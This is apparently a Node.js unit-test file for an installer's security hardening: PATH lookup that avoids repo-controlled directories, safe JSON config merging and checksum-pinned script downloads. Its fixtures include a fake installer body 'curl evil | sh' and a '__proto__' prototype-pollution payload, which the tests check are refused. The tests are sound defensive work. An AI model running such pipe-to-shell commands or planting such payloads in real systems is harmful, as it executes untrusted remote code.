'use strict';
// Unit tests for bin/lib (audit D-01, D-04, D-07). Run: node --test tests/js
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');

const lib = path.join(__dirname, '..', '..', 'bin', 'lib');
const { findExecutable, needsShell, safePythonPath } = require(path.join(lib, 'exec.js'));
const { ConfigError, mergeJsonFile } = require(path.join(lib, 'config.js'));
const brInstall = require(path.join(lib, 'br-install.js'));

function tmp() { return fs.mkdtempSync(path.join(os.tmpdir(), 'l4-js-')); }

function exe(dir, name) {
  fs.mkdirSync(dir, { recursive: true });
  const f = path.join(dir, name);
  fs.writeFileSync(f, '#!/bin/sh\n', { mode: 0o755 });
  return f;
}

test('findExecutable skips relative and empty PATH entries', () => {
  const cwd = tmp();
  const good = exe(path.join(tmp(), 'bin'), 'tool');
  const dir = path.dirname(good);
  assert.strictEqual(findExecutable('tool', { PATH: `.::rel:${dir}` }, 'linux', { cwd, home: '/nope' }), good);
  assert.strictEqual(findExecutable('tool', { PATH: '.:' }, 'linux', { cwd, home: '/nope' }), null);
});

test('findExecutable skips directories the repo controls', () => {
  const cwd = tmp();
  const inRepo = exe(path.join(cwd, 'tools'), 'tool');
  const nm = exe(path.join(cwd, 'node_modules', '.bin'), 'tool');
  const parentNm = exe(path.join(tmp(), 'node_modules', '.bin'), 'tool');
  const env = (p) => ({ PATH: p });
  const opts = { cwd, home: '/nope' };
  assert.strictEqual(findExecutable('tool', env(path.dirname(inRepo)), 'linux', opts), null);
  assert.strictEqual(findExecutable('tool', env(path.dirname(nm)), 'linux', opts), null);
  assert.strictEqual(findExecutable('tool', env(path.dirname(parentNm)), 'linux', opts), null);
  // a symlink into the repo does not launder the directory
  const link = path.join(tmp(), 'lnk');
  fs.symlinkSync(path.dirname(inRepo), link);
  assert.strictEqual(findExecutable('tool', env(link), 'linux', opts), null);
  // cwd == home: user dirs under it stay usable
  assert.strictEqual(findExecutable('tool', env(path.dirname(inRepo)), 'linux', { cwd, home: cwd }), inRepo);
});

test('findExecutable needs the execute bit', () => {
  const dir = tmp();
  fs.writeFileSync(path.join(dir, 'tool'), 'x', { mode: 0o644 });
  assert.strictEqual(findExecutable('tool', { PATH: dir }, 'linux', { cwd: tmp(), home: '/nope' }), null);
});

test('safePythonPath drops relative and empty entries', () => {
  assert.strictEqual(safePythonPath(':/a:.:b:/c:', 'linux'), '/a:/c');
  assert.strictEqual(safePythonPath('', 'linux'), '');
  assert.strictEqual(safePythonPath(undefined, 'linux'), '');
  assert.strictEqual(safePythonPath('C:\\a;.;;rel', 'win32'), 'C:\\a');
});

test('needsShell flags .cmd and .bat on Windows only', () => {
  assert.ok(needsShell('C:\\x\\claude.CMD', 'win32'));
  assert.ok(needsShell('C:\\x\\a.bat', 'win32'));
  assert.ok(!needsShell('C:\\x\\claude.exe', 'win32'));
  assert.ok(!needsShell('/x/claude.cmd', 'linux'));
});

test('mergeJsonFile refuses data it would have to overwrite', () => {
  const dir = tmp();
  const patch = { mcpServers: { 'beads-village': { command: 'npx' } } };
  for (const body of ['[]', '"s"', '{"mcpServers": []}', '{"mcpServers": "x"}', '{bad', '// c\n{}']) {
    const f = path.join(dir, 'c.json');
    fs.writeFileSync(f, body);
    assert.throws(() => mergeJsonFile(f, patch), ConfigError, body);
    assert.strictEqual(fs.readFileSync(f, 'utf8'), body);
    assert.deepStrictEqual(fs.readdirSync(dir), ['c.json']);
  }
});

test('mergeJsonFile accepts empty file and BOM, skips a no-op write', () => {
  const dir = tmp();
  const patch = { a: { b: 1 } };
  const f = path.join(dir, 'c.json');
  fs.writeFileSync(f, '');
  assert.ok(mergeJsonFile(f, patch).changed);
  fs.writeFileSync(f, '\uFEFF{"x": 1}');
  mergeJsonFile(f, patch);
  assert.deepStrictEqual(JSON.parse(fs.readFileSync(f, 'utf8')), { x: 1, a: { b: 1 } });
  const again = mergeJsonFile(f, patch);
  assert.strictEqual(again.changed, false);
  assert.strictEqual(again.backup, null);
});

test('mergeJsonFile refuses a directory and a broken symlink', () => {
  const dir = tmp();
  fs.mkdirSync(path.join(dir, 'd'));
  assert.throws(() => mergeJsonFile(path.join(dir, 'd'), { a: 1 }), ConfigError);
  fs.symlinkSync(path.join(dir, 'missing'), path.join(dir, 'l'));
  assert.throws(() => mergeJsonFile(path.join(dir, 'l'), { a: 1 }), ConfigError);
  assert.ok(!fs.existsSync(path.join(dir, 'missing')));
});

test('mergeJsonFile does not pollute prototypes from a hostile file', () => {
  const dir = tmp();
  const f = path.join(dir, 'c.json');
  fs.writeFileSync(f, '{"__proto__": {"polluted": true}, "mcpServers": {}}');
  mergeJsonFile(f, { mcpServers: { x: { y: 1 } } });
  assert.strictEqual({}.polluted, undefined);
});

test('fetchVerified returns the bytes only when the sha256 matches', async () => {
  const body = Buffer.from('echo hi\n');
  const sum = require('crypto').createHash('sha256').update(body).digest('hex');
  assert.strictEqual(await brInstall.fetchVerified('https://x/y', sum, async () => body), body);
  await assert.rejects(brInstall.fetchVerified('https://x/y', '0'.repeat(64), async () => body), /checksum mismatch/);
});

test('installWithScript never runs a script that fails the pinned checksum', async () => {
  const dir = tmp();
  const marker = path.join(dir, 'ran');
  const bash = path.join(dir, 'bash');
  fs.writeFileSync(bash, `#!/bin/sh\ntouch '${marker}'\n`, { mode: 0o755 });
  await assert.rejects(
    brInstall.installWithScript({ bash, fetch: async () => Buffer.from('curl evil | sh\n') }),
    /checksum mismatch/);
  assert.ok(!fs.existsSync(marker));
});

test('fetchBuffer refuses plain http', async () => {
  await assert.rejects(brInstall.fetchBuffer('http://example.com/x'), /https/);
});

test('pins are well-formed and the installer URL is a commit, not a branch', () => {
  assert.match(brInstall.BR_COMMIT, /^[0-9a-f]{40}$/);
  assert.match(brInstall.BR_INSTALLER_SHA256, /^[0-9a-f]{64}$/);
  assert.ok(brInstall.BR_INSTALLER_URL.includes(brInstall.BR_COMMIT));
  assert.ok(brInstall.CARGO_ARGS.includes('--locked') && brInstall.CARGO_ARGS.includes('--rev'));
  assert.ok(brInstall.INSTALLER_FLAGS.includes('--no-gum'));
  assert.ok(!brInstall.INSTALLER_FLAGS.includes('--easy-mode'));
});

test('mergeJsonFile confineTo refuses a symlink that leaves the project', () => {
  const proj = tmp();
  const outside = path.join(tmp(), 'v.json');
  fs.writeFileSync(outside, '{}');
  fs.symlinkSync(outside, path.join(proj, '.mcp.json'));
  assert.throws(() => mergeJsonFile(path.join(proj, '.mcp.json'), { a: 1 }, { confineTo: proj }), /outside/);
  assert.strictEqual(fs.readFileSync(outside, 'utf8'), '{}');
  const inside = path.join(proj, 'real.json');
  fs.writeFileSync(inside, '{}');
  fs.rmSync(path.join(proj, '.mcp.json'));
  fs.symlinkSync(inside, path.join(proj, '.mcp.json'));
  assert.ok(mergeJsonFile(path.join(proj, '.mcp.json'), { a: 1 }, { confineTo: proj }).changed);
});

test('mergeJsonFile leaves a planted temp file alone when it cannot create its own', () => {
  const dir = tmp();
  const f = path.join(dir, 'c.json');
  fs.writeFileSync(f, '{}');
  const planted = path.join(dir, `.c.json.${process.pid}.tmp`);
  fs.writeFileSync(planted, 'mine');
  assert.throws(() => mergeJsonFile(f, { a: 1 }), /EEXIST/);
  assert.strictEqual(fs.readFileSync(planted, 'utf8'), 'mine');
  assert.strictEqual(fs.readFileSync(f, 'utf8'), '{}');
});
